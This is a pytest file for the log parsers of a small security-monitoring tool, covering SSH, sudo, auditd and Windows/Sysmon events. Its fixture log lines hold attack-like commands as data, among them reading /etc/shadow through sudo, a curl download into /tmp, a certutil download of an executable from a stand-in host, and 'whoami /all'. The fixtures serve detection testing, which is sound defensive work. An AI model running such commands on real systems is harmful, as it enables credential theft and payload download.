import json

from minisoc.parsers import parse_auditd, parse_journald, parse_windows


def jline(ident, msg, ts=1798341981799304, **extra):
    return json.dumps({"__REALTIME_TIMESTAMP": str(ts), "_HOSTNAME": "fedora",
                       "SYSLOG_IDENTIFIER": ident, "MESSAGE": msg, **extra})


# ---------------------------------------------------------------- journald

def test_ssh_failed_invalid_user():
    [ev] = parse_journald([jline("sshd-session",
                                 "Failed password for invalid user admin from 203.0.113.5 port 52144 ssh2")])
    assert ev["logsource"] == {"product": "linux", "service": "sshd"}
    assert (ev["event_action"], ev["outcome"], ev["user"], ev["src_ip"], ev["src_port"]) == \
        ("ssh_login", "failure", "admin", "203.0.113.5", 52144)
    assert ev["timestamp"] == "2026-12-27T03:26:21.799304+00:00"
    assert ev["host"] == "fedora"


def test_ssh_accepted_publickey():
    [ev] = parse_journald([jline("sshd", "Accepted publickey for alice from 10.0.0.7 port 40000 ssh2: ED25519 SHA256:x")])
    assert (ev["outcome"], ev["user"], ev["auth_method"]) == ("success", "alice", "publickey")


def test_ssh_invalid_user_is_separate_action():
    [ev] = parse_journald([jline("sshd-session", "Invalid user oracle from 198.51.100.9 port 1234")])
    assert ev["event_action"] == "ssh_invalid_user"


def test_unrecognized_message_still_yields_event():
    [ev] = parse_journald([jline("sshd-session", "Connection closed by 10.0.0.1 port 22 [preauth]")])
    assert "event_action" not in ev and ev["message"].startswith("Connection closed")


def test_byte_array_message():
    [ev] = parse_journald([jline("sshd", list(b"Invalid user b\xffd from 1.2.3.4 port 5"))])
    assert ev["user"] == "b\ufffdd"


def test_sudo_command():
    [ev] = parse_journald([jline("sudo",
                                 "alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow")])
    assert ev["event_action"] == "sudo_command" and ev["outcome"] == "success"
    assert (ev["user"], ev["target_user"], ev["Image"], ev["CommandLine"]) == \
        ("alice", "root", "/usr/bin/cat", "/usr/bin/cat /etc/shadow")
    assert ev["logsource"]["category"] == "process_creation" and ev["User"] == "alice"


def test_sudo_not_in_sudoers():
    [ev] = parse_journald([jline("sudo",
                                 "bob : user NOT in sudoers ; TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash")])
    assert ev["outcome"] == "failure" and ev["reason"] == "user NOT in sudoers"


def test_sudo_pam_failure_and_session_noise():
    evs = list(parse_journald([
        jline("sudo", "pam_unix(sudo:auth): authentication failure; logname=bob uid=1001 euid=0 tty=/dev/pts/1 ruser=bob rhost=  user=bob"),
        jline("sudo", "pam_unix(sudo:session): session opened for user root(uid=0) by alice(uid=1000)"),
    ]))
    assert (evs[0]["event_action"], evs[0]["user"]) == ("sudo_auth", "bob")
    assert "event_action" not in evs[1]


def test_label_passthrough():
    [ev] = parse_journald([jline("sshd", "Invalid user x from 1.1.1.1 port 1", label={"attack": "T1110"})])
    assert ev["label"] == {"attack": "T1110"}


# ---------------------------------------------------------------- auditd

AUDIT_EXEC = """\
type=SYSCALL msg=audit(1798341981.123:4242): arch=c000003e syscall=59 success=yes exit=0 a0=55d1 a1=55d2 ppid=100 pid=101 auid=1000 uid=0 comm="curl" exe="/usr/bin/curl" key="exec"\x1dAUID="alice" UID="root"
type=EXECVE msg=audit(1798341981.123:4242): argc=3 a0="curl" a1="-o" a2=2F746D702F782073682E7368
type=CWD msg=audit(1798341981.123:4242): cwd="/tmp"
type=PROCTITLE msg=audit(1798341981.123:4242): proctitle=6375726C002D6F
type=EOE msg=audit(1798341981.123:4242):
type=USER_AUTH msg=audit(1798341990.000:4243): pid=7 uid=0 auid=4294967295 msg='op=PAM:authentication grantors=? acct="root" exe="/usr/sbin/sshd" hostname=203.0.113.5 addr=203.0.113.5 terminal=ssh res=failed'
type=USER_LOGIN msg=audit(1798341995.000:4244): pid=8 uid=0 msg='op=login acct="alice" exe="/usr/sbin/sshd" addr=? res=success'
"""


def test_auditd_groups_and_decodes_execve():
    evs = list(parse_auditd(AUDIT_EXEC.split("\n")))
    assert len(evs) == 3
    ex = evs[0]
    assert ex["record_types"] == ["SYSCALL", "EXECVE", "CWD", "PROCTITLE"]
    assert ex["logsource"]["category"] == "process_creation"
    assert ex["CommandLine"] == "curl -o /tmp/x sh.sh"  # a2 was hex-encoded because of the space
    assert (ex["Image"], ex["User"], ex["key"], ex["cwd"]) == ("/usr/bin/curl", "alice", "exec", "/tmp")
    assert ex["proctitle"] == "curl -o"
    assert ex["a0"] == "55d1" and ex["syscall"] == "59"  # SYSCALL's a0, not EXECVE's


def test_auditd_user_auth_and_login():
    _, auth, login = parse_auditd(AUDIT_EXEC.split("\n"))
    assert (auth["event_action"], auth["outcome"], auth["user"], auth["src_ip"]) == \
        ("user_auth", "failure", "root", "203.0.113.5")
    assert (login["outcome"], login["user"]) == ("success", "alice") and "src_ip" not in login


def test_auditd_ignores_garbage():
    assert list(parse_auditd(["not an audit line", ""])) == []


# ---------------------------------------------------------------- Windows

def test_windows_flat_4625():
    line = json.dumps({"EventID": 4625, "TimeCreated": "2026-12-27T10:00:00.1234567Z", "Computer": "WIN10",
                       "Channel": "Security", "TargetUserName": "Administrator", "IpAddress": "198.51.100.2",
                       "LogonType": 3})
    [ev] = parse_windows([line])
    assert ev["logsource"] == {"product": "windows", "service": "security"}
    assert (ev["event_action"], ev["outcome"], ev["user"], ev["src_ip"]) == \
        ("logon", "failure", "Administrator", "198.51.100.2")
    assert ev["timestamp"] == "2026-12-27T10:00:00.123456+00:00"
    assert ev["EventID"] == 4625 and ev["LogonType"] == 3


def test_windows_evtx_dump_sysmon_process():
    line = json.dumps({"Event": {
        "System": {"EventID": {"#text": "1"}, "Channel": "Microsoft-Windows-Sysmon/Operational",
                   "Computer": "WIN10", "TimeCreated": {"#attributes": {"SystemTime": "2026-12-27T10:00:00Z"}}},
        "EventData": {"Image": "C:\\Windows\\System32\\certutil.exe",
                      "CommandLine": "certutil -urlcache -f http://x/a.exe a.exe", "User": "WIN10\\bob"}}})
    [ev] = parse_windows([line])
    assert ev["logsource"] == {"product": "windows", "service": "sysmon", "category": "process_creation"}
    assert ev["Image"].endswith("certutil.exe") and ev["EventID"] == 1 and ev["host"] == "WIN10"


def test_windows_4688_maps_to_sigma_fields():
    line = json.dumps({"EventID": "4688", "TimeCreated": "2026-12-27T10:00:00+05:30", "Channel": "Security",
                       "NewProcessName": "C:\\Windows\\System32\\whoami.exe", "CommandLine": "whoami /all",
                       "SubjectUserName": "bob", "IpAddress": "-"})
    [ev] = parse_windows([line])
    assert ev["logsource"]["category"] == "process_creation"
    assert (ev["Image"], ev["User"]) == ("C:\\Windows\\System32\\whoami.exe", "bob")
    assert ev["timestamp"] == "2026-12-27T04:30:00.000000+00:00"


def test_windows_vendor_field_named_host_does_not_clash():
    line = json.dumps({"EventID": 4689, "TimeCreated": "2020-10-18 07:50:06.220", "Channel": "Security",
                       "Computer": "WORKSTATION5", "host": "wec.internal", "timestamp": "x"})
    [ev] = parse_windows([line])
    assert ev["host"] == "WORKSTATION5" and ev["raw_host"] == "wec.internal" and ev["raw_timestamp"] == "x"


def test_iter_dir_merges_files_in_time_order(tmp_path):
    from minisoc.parsers import iter_dir, load_dir
    (tmp_path / "journald.jsonl").write_text("\n".join(
        jline("sshd", f"Invalid user u{i} from 1.2.3.4 port {i}", ts=1798341981000000 + s) for i, s in
        enumerate([5_000_000, 1_000_000, 3_000_000])) + "\n")
    (tmp_path / "windows.jsonl").write_text(
        json.dumps({"EventID": 4625, "TimeCreated": "2026-12-27T03:26:23Z", "Channel": "Security"}) + "\n" +
        json.dumps({"EventID": 4625, "TimeCreated": "2026-12-27T03:26:20Z", "Channel": "Security"}) + "\n")
    streamed = [e["timestamp"] for e in iter_dir(tmp_path)]
    assert streamed == sorted(streamed) and len(streamed) == 5
    assert sorted(streamed) == sorted(e["timestamp"] for e in load_dir(tmp_path))
